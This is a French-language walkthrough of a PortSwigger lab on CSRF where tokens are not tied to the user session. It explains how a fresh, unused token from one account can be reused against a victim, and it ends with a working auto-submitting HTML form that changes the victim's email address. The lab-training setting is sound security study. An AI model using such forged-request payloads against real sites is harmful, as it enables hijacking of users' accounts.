---
icon: repeat
---

# CSRF avec jeton non lié à la session

### CSRF where token is not tied to user session

{% embed url="https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session" %}

#### Objectif du labo

Changer l’adresse e-mail de la victime via une attaque CSRF. L’application utilise des jetons CSRF, mais ceux-ci ne sont **pas liés à la session utilisateur**.

#### Constatations

Chaque jeton CSRF n’est **valable qu’une seule fois**.

<figure><img src="../../.gitbook/assets/{65FB9241-4579-4E37-8EA5-AA2EF11B897A}.png" alt=""><figcaption></figcaption></figure>

* Les jetons **ne sont pas associés à la session** : un jeton obtenu avec l’utilisateur _A_ peut être utilisé pour cibler _B_.

<figure><img src="../../.gitbook/assets/{AB04E45C-F9F7-426F-96AD-48EB82B231A1}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{753795FD-AF32-422B-92CC-D7BB501B017D}.png" alt=""><figcaption></figcaption></figure>

#### Stratégie d’exploitation

1. **Récupérer un jeton CSRF neuf** sans l’utiliser (intercepter une nouvelle requête pour obtenir un jeton encore valide).
2. **Héberger un formulaire piégé** sur le serveur d’exploit qui envoie une requête POST de changement d’e-mail en réutilisant **ce jeton**.
3. Quand la victime visite la page piégée, le formulaire s’envoie automatiquement et **modifie son e-mail**.

```html
<form class="login-form" name="change-email-form" action="https://0abb002803dad06d8096038d003a0088.web-security-academy.net/my-account/change-email" method="POST">
          <input required="" type="email" name="email" value="hacked@byjordan.com">
           <input required="" type="hidden" name="csrf" value="LMds3vzdHoalpvvZ6EHmKpg2M00olc4A">
  </form>

<script>
   document.forms[0].submit();
</script>
```
